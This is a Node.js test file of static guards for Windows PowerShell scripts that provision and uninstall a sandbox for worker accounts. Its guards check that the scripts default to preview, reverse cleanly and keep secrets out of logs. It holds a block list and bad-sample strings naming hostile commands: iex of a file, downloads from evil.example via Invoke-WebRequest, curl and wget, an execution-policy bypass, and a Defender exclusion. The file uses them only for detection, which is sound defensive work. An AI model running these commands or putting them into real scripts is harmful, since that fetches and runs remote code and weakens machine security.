/**
 * Static guards for Windows fence operator scripts (P16c-2).
 * Runs on Ubuntu. Each test names the wrong variant it catches and fails on a
 * bad sample string, not only on the real scripts.
 *
 * Collected path note: orchestrator timonTests lists `../scripts/*.test.mjs`
 * (one level). This nested file is exercised with
 * `node --test scripts/winfence/scripts.test.mjs`; widen the package glob to
 * `../scripts/winfence/*.test.mjs` so CI's npm test picks it up.
 */
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { readFileSync, readdirSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = dirname(fileURLToPath(import.meta.url));
const ROOT = join(HERE, '..', '..');
const ORCH = join(ROOT, 'orchestrator');
const PLAN_JSON = join(HERE, 'plan-steps.json');
const EXPORT_TS = join(ORCH, 'src', 'host', 'windows-fence-plan-export.ts');

const SCRIPT_NAMES = [
  'provision-winfence.ps1',
  'rotate-winfence-password.ps1',
  'uninstall-winfence.ps1',
  // P16d-11: moves an existing fence to the worker drive; the same rules as the other operator scripts.
  'move-winfence-slot-root.ps1',
];

function readScripts() {
  return Object.fromEntries(
    SCRIPT_NAMES.map((name) => [name, readFileSync(join(HERE, name), 'utf8')]),
  );
}

function allScriptText(scripts = readScripts()) {
  return Object.values(scripts).join('\n');
}

/** Patterns that must never appear in operator scripts. */
const FORBIDDEN = {
  invokeExpression: /\bInvoke-Expression\b|\biex\b/i,
  download: /\bInvoke-WebRequest\b|\bStart-BitsTransfer\b|\bNet\.WebClient\b|\bcurl\b|\bwget\b/i,
  setExecutionPolicy: /\bSet-ExecutionPolicy\b/i,
  defenderExclusion: /\bAdd-MpPreference\b/i,
  forbiddenAceSid: /\bS-1-1-0\b|\bS-1-5-11\b|\bS-1-5-32-545\b/,
  forbiddenAceName: /\bEveryone\b|\bAuthenticated Users\b|(?<![A-Za-z])Users(?![A-Za-z])/,
};

/**
 * Password secret must not be passed to Write-* or Start-Transcript.
 * Catches Write-Host $plainPassword, Write-Output $oneTimePassword, etc.
 */
const PASSWORD_WRITE = /\b(Write-\w+|Start-Transcript)\b[^\n]*\$(?:plain|password|oneTime|otp|secret|pwd|pass|newPass|cred)\w*/i;
const PASSWORD_WRITE_REVERSE = /\$(?:plain|password|oneTime|otp|secret|pwd|pass|newPass|cred)\w*[^\n]*\b(Write-\w+|Start-Transcript)\b/i;

function assertForbiddenAbsent(label, pattern, text) {
  assert.equal(pattern.test(text), false, label);
}

function assertForbiddenPresent(label, pattern, sample) {
  assert.equal(pattern.test(sample), true, `${label}: bad sample must match`);
}

// ---------------------------------------------------------------------------
// Forbidden primitives — each fails on a bad sample, then on the real scripts
// ---------------------------------------------------------------------------

test('scripts contain no Invoke-Expression / iex (wrong: a remote string is eval’d into the admin session)', () => {
  assertForbiddenPresent('Invoke-Expression sample', FORBIDDEN.invokeExpression, 'Invoke-Expression $remote');
  assertForbiddenPresent('iex sample', FORBIDDEN.invokeExpression, 'iex (Get-Content evil.ps1 -Raw)');
  assertForbiddenAbsent('real scripts Invoke-Expression', FORBIDDEN.invokeExpression, allScriptText());
});

test('scripts contain no download helpers (wrong: a provision script fetches and runs a payload)', () => {
  for (const sample of [
    'Invoke-WebRequest https://evil.example/a.ps1',
    'Start-BitsTransfer -Source http://x/y',
    '(New-Object Net.WebClient).DownloadString("http://x")',
    'curl https://evil.example/a.ps1',
    'wget https://evil.example/a.ps1',
  ]) {
    assertForbiddenPresent(`download sample: ${sample.slice(0, 40)}`, FORBIDDEN.download, sample);
  }
  assertForbiddenAbsent('real scripts download', FORBIDDEN.download, allScriptText());
});

test('scripts contain no Set-ExecutionPolicy (wrong: the script permanently loosens the machine policy)', () => {
  assertForbiddenPresent('Set-ExecutionPolicy sample', FORBIDDEN.setExecutionPolicy, 'Set-ExecutionPolicy Bypass -Scope LocalMachine');
  assertForbiddenAbsent('real scripts Set-ExecutionPolicy', FORBIDDEN.setExecutionPolicy, allScriptText());
});

test('scripts contain no Defender exclusion (wrong: Add-MpPreference opens an AV hole for the workers root)', () => {
  assertForbiddenPresent('Add-MpPreference sample', FORBIDDEN.defenderExclusion, 'Add-MpPreference -ExclusionPath D:\\TimonWorkers');
  assertForbiddenAbsent('real scripts Defender', FORBIDDEN.defenderExclusion, allScriptText());
});

test('scripts never grant write ACEs to Everyone / Users / Authenticated Users or their SIDs (wrong: a broad ACE voids the write guard)', () => {
  // Assignment-style targets only. Listing the SIDs/names in a refusal allow-list is required.
  const aceTarget = /(?:writeAces|AddAccessRule|FileSystemAccessRule|IdentityReference)\s*[=:(][^\n]*(?:S-1-1-0|S-1-5-11|S-1-5-32-545|\bEveryone\b|\bAuthenticated Users\b|(?<![A-Za-z\\])Users(?![A-Za-z]))/i;
  for (const sample of [
    'writeAces = @("S-1-1-0")',
    "writeAces = @('S-1-5-11')",
    'AddAccessRule(… S-1-5-32-545 …)',
    "IdentityReference = 'Everyone'",
    "FileSystemAccessRule('Authenticated Users', 'Write', ...)",
    "writeAces = @('Users')",
  ]) {
    assert.equal(aceTarget.test(sample), true, `bad ACE target sample must match: ${sample}`);
  }
  assert.equal(aceTarget.test(allScriptText()), false, 'real scripts must not assign forbidden ACE targets');
  // Allow-list presence is expected
  assert.match(allScriptText(), /S-1-1-0/, 'refusal list names S-1-1-0');
  assert.match(allScriptText(), /ForbiddenWriteAce/, 'scripts keep an explicit forbidden-ACE list');
});

test('password secrets are never passed to Write-* or Start-Transcript (wrong: the one-time password lands in a log)', () => {
  for (const sample of [
    'Write-Host "password=$plainPassword"',
    'Write-Output $oneTimePassword',
    'Write-Verbose $otp',
    'Start-Transcript; Write-Host $password',
    '$plain | Write-Host',
    'Write-Host $newPass',
  ]) {
    const hit = PASSWORD_WRITE.test(sample) || PASSWORD_WRITE_REVERSE.test(sample);
    assert.equal(hit, true, `password Write-* sample must match: ${sample}`);
  }
  const text = allScriptText();
  assert.equal(PASSWORD_WRITE.test(text), false, 'real scripts must not Write-* a password variable');
  assert.equal(PASSWORD_WRITE_REVERSE.test(text), false, 'real scripts must not pipe a password into Write-*');
  // Console host show is allowed; Write-* of the secret is not.
  assert.match(text, /\[Console\]::Out\.WriteLine/, 'one-time password uses Console.Out, not Write-*');
});

// ---------------------------------------------------------------------------
// Preview default and throwaway markers
// ---------------------------------------------------------------------------

test('provision defaults to preview and supports -Throwaway test accounts (wrong: Apply is the default or throwaway touches D:\\TimonWorkers)', () => {
  const provision = readScripts()['provision-winfence.ps1'];
  assert.match(provision, /\[switch\]\$Apply/, 'Apply is an opt-in switch');
  assert.match(provision, /\[switch\]\$Throwaway/, 'Throwaway switch exists');
  assert.match(provision, /timon-test-w1/, 'throwaway account w1');
  assert.match(provision, /timon-test-w2/, 'throwaway account w2');
  assert.match(provision, /Preview only/, 'preview message when -Apply is absent');
  assert.match(provision, /must not use D:\\TimonWorkers|never touches D:\\TimonWorkers|never D:\\TimonWorkers/i);
  // Bad sample: Apply is on by default
  const bad = 'param([switch]$WhatIf)\nif (-not $WhatIf) { New-LocalUser ... }';
  assert.equal(/\[switch\]\$Apply/.test(bad), false, 'bad sample lacks -Apply switch');
});

test('every script refuses to change the machine without -Apply (wrong: uninstall/rotate always mutate)', () => {
  const scripts = readScripts();
  for (const [name, text] of Object.entries(scripts)) {
    assert.match(text, /\[switch\]\$Apply/, `${name} has -Apply`);
    assert.match(text, /if\s*\(\s*-not\s*\$Apply\s*\)/, `${name} exits early without -Apply`);
    assert.match(text, /Preview only/, `${name} prints preview-only`);
  }
  const bad = 'Remove-LocalUser -Name timon-w1  # always runs';
  assert.equal(/if\s*\(\s*-not\s*\$Apply\s*\)/.test(bad), false, 'bad sample has no Apply gate');
});

// ---------------------------------------------------------------------------
// Shared plan JSON equals fresh planProvision
// ---------------------------------------------------------------------------

test('plan-steps.json equals fresh planProvision output (wrong: scripts keep a stale hard-coded step list)', () => {
  const onDisk = JSON.parse(readFileSync(PLAN_JSON, 'utf8'));
  const result = spawnSync(
    process.execPath,
    ['--import', 'tsx', EXPORT_TS, '--stdout'],
    { cwd: ORCH, encoding: 'utf8', env: process.env },
  );
  assert.equal(result.status, 0, `export --stdout failed: ${result.stderr}`);
  const fresh = JSON.parse(result.stdout);
  assert.deepEqual(onDisk, fresh, 'plan-steps.json is stale — run: node scripts/winfence/export-plan.mjs');

  // Bad sample: a truncated / hand-edited plan must not equal fresh output
  const stale = structuredClone(onDisk);
  stale.default.steps = stale.default.steps.slice(0, 1);
  assert.notDeepEqual(stale, fresh, 'truncatedated plan sample must differ from fresh export');

  assert.equal(onDisk.throwaway.config.accounts.w1, 'timon-test-w1');
  assert.equal(onDisk.throwaway.config.accounts.w2, 'timon-test-w2');
  assert.equal(onDisk.throwaway.config.workersRoot, '__THROWAWAY_ROOT__');
  assert.ok(!JSON.stringify(onDisk.throwaway).includes('D:\\\\TimonWorkers') && !JSON.stringify(onDisk.throwaway).includes('D:\\TimonWorkers'));
});

test("the default plan provisions the General's slot wg with every step w3 has, in w3's order; the throwaway plan has none (wrong: the General's account is half set up, or test accounts grow a General)", () => {
  const onDisk = JSON.parse(readFileSync(PLAN_JSON, 'utf8'));
  const share = (steps, slot) => {
    const mark = new RegExp(`-${slot}(?=-|$)`);
    return steps.filter((step) => mark.test(step.id)).map((step) => `${step.kind} ${step.id.replace(mark, '-<slot>')}`);
  };
  const steps = onDisk.default.steps;
  assert.deepEqual(share(steps, 'wg'), share(steps, 'w3'));
  assert.ok(share(steps, 'wg').length >= 10);
  const ids = steps.map((step) => step.id);
  for (const id of ids.filter((x) => /-wg(?=-|$)/.test(x))) {
    assert.ok(ids.indexOf(id) > ids.indexOf(id.replace(/-wg(?=-|$)/, '-w3')), id);
  }
  assert.equal(steps.find((step) => step.id === 'create-account-wg').account, 'timon-general');
  assert.deepEqual(share(onDisk.throwaway.steps, 'wg'), []);
});

test('PowerShell scripts read plan-steps.json instead of hard-coding the step list (wrong: steps duplicated in the .ps1)', () => {
  const provision = readScripts()['provision-winfence.ps1'];
  const uninstall = readScripts()['uninstall-winfence.ps1'];
  assert.match(provision, /plan-steps\.json/, 'provision loads the shared JSON');
  assert.match(uninstall, /plan-steps\.json/, 'uninstall loads the shared JSON');
  assert.match(provision, /ConvertFrom-Json/, 'provision parses JSON');
  const bad = '# steps hard-coded\n$steps = @(@{kind="create-group"})';
  assert.equal(/plan-steps\.json/.test(bad), false, 'hard-coded sample lacks plan-steps.json');
});

// ---------------------------------------------------------------------------
// Uninstall reverses every provision kind
// ---------------------------------------------------------------------------

test('uninstall covers every provision step kind in reverse (wrong: a kind is skipped or order stays forward)', () => {
  const plan = JSON.parse(readFileSync(PLAN_JSON, 'utf8'));
  const kinds = [...new Set(plan.default.steps.map((s) => s.kind))];
  assert.ok(kinds.length >= 8, `expected many provision kinds, got ${kinds.join(',')}`);

  const uninstall = readScripts()['uninstall-winfence.ps1'];
  assert.match(uninstall, /\[array\]::Reverse/, 'uninstall reverses the step list');
  assert.match(uninstall, /Assert-ManifestMatchesLive|differs from the manifest/, 'uninstall refuses on drift');

  for (const kind of kinds) {
    // Each kind has a switch branch in Invoke-ReverseStep
    const branch = new RegExp(`['"]${kind}['"]\\s*\\{`);
    assert.equal(
      branch.test(uninstall),
      true,
      `uninstall must reverse provision kind ${kind}`,
    );
  }

  // Bad sample: forward-only uninstall missing create-group reverse
  const bad = `
    $ReverseKindOrder = @('write-manifest','set-acl')
    switch ($Step.kind) { 'write-manifest' { } 'set-acl' { } }
  `;
  for (const kind of kinds) {
    const branch = new RegExp(`['"]${kind}['"]\\s*\\{`);
    if (kind === 'create-group' || kind === 'create-account') {
      assert.equal(branch.test(bad), false, `bad sample must miss reverse for ${kind}`);
    }
  }
});

test('uninstall refuses when live state differs from the manifest (wrong: drift is ignored and accounts are deleted anyway)', () => {
  const uninstall = readScripts()['uninstall-winfence.ps1'];
  assert.match(uninstall, /uninstall refused/, 'refusal message present');
  assert.match(uninstall, /sddlAfter|SID/, 'compares SDDL or SID');
  const bad = 'Remove-LocalUser -Name $account  # no manifest check';
  assert.equal(/uninstall refused/.test(bad), false, 'bad sample has no refusal');
});

// ---------------------------------------------------------------------------
// SDDL recording and README
// ---------------------------------------------------------------------------

test('provision records SDDL before/after in the manifest (wrong: ACL changes leave no restore path)', () => {
  const provision = readScripts()['provision-winfence.ps1'];
  assert.match(provision, /sddlBefore/, 'records sddlBefore');
  assert.match(provision, /sddlAfter/, 'records sddlAfter');
  assert.match(provision, /Get-PathSddl|Get-Acl/, 'reads ACL SDDL');
  const bad = 'Set-Acl -Path $p -AclObject $acl  # no SDDL record';
  assert.equal(/sddlBefore/.test(bad), false, 'bad sample lacks sddlBefore');
});

test('provision stops the broker tasks before it replaces the launcher (wrong: Copy-Item -Force over a held timon-winfence.exe throws IOException)', () => {
  const provision = readScripts()['provision-winfence.ps1'];
  assert.match(provision, /function Stop-FenceBrokersForLauncherReplace/, 'helper stops brokers before replace');
  assert.match(provision, /Stop-ScheduledTask/, 'stops TimonWinfence-* tasks');
  assert.match(provision, /nothing was replaced/, 'refuses with PIDs when the launcher is still held');
  // The hash-diff replace path must call the helper before Copy-Item (once per apply).
  const replaceThenCopy =
    /Get-FileSha256 \$launcherPath\) -ne \(Get-FileSha256 \$LauncherSource\)[\s\S]*?Stop-FenceBrokersForLauncherReplace[\s\S]*?Copy-Item -LiteralPath \$LauncherSource/;
  assert.match(provision, replaceThenCopy, 'stop precedes Copy-Item when the installed launcher hash differs');
  assert.match(provision, /Restart-FenceBroker -TaskName \$taskName/, 'brokers are started again after apply');
  const bad = [
    'elseif ((Get-FileSha256 $launcherPath) -ne (Get-FileSha256 $LauncherSource)) {',
    '  Copy-Item -LiteralPath $LauncherSource -Destination $launcherPath -Force',
    '}',
  ].join('\n');
  assert.equal(replaceThenCopy.test(bad), false, 'bad sample copies without stopping brokers');
});

// `"$Name: text"` does not parse in PowerShell (`$scope:name` syntax); `${Name}:` does. The Ubuntu CI has no
// PowerShell, so a script that no longer parses would only fail on the operator's machine.
const COLON_AFTER_VARIABLE = /"[^"\n]*\$[A-Za-z_]\w*:(?![A-Za-z_\\])[^"\n]*"/;

test('no script puts a colon right after a variable in a double-quoted string (wrong: the whole script fails to parse)', () => {
  for (const [name, text] of Object.entries(readScripts())) {
    const hit = text.split('\n').find((line) => COLON_AFTER_VARIABLE.test(line));
    assert.equal(hit, undefined, `${name}: ${hit}`);
  }
  assert.equal(COLON_AFTER_VARIABLE.test('throw "cannot replace launcher $LauncherPath: still running"'), true, 'bad sample is caught');
  assert.equal(COLON_AFTER_VARIABLE.test('throw "cannot replace launcher ${LauncherPath}: still running"'), false);
  assert.equal(COLON_AFTER_VARIABLE.test('"$env:TEMP and $script:x"'), false, 'scope and drive qualifiers stay allowed');
});

test('README documents preview default, throwaway, and -Apply (wrong: operators are told to run Apply first)', () => {
  const readme = readFileSync(join(HERE, 'README.md'), 'utf8');
  assert.match(readme, /preview/i);
  assert.match(readme, /-Apply/);
  assert.match(readme, /Throwaway|timon-test-w1/);
  assert.match(readme, /plan-steps\.json/);
  const bad = '# Always run with -Apply';
  assert.equal(/preview/i.test(bad), false, 'bad README sample lacks preview');
});

test('expected script files exist next to the plan JSON', () => {
  const names = new Set(readdirSync(HERE));
  for (const name of [...SCRIPT_NAMES, 'winfence-rights.ps1', 'plan-steps.json', 'README.md', 'export-plan.mjs', 'scripts.test.mjs', 'worker-root.test.mjs']) {
    assert.ok(names.has(name), `missing ${name}`);
  }
});
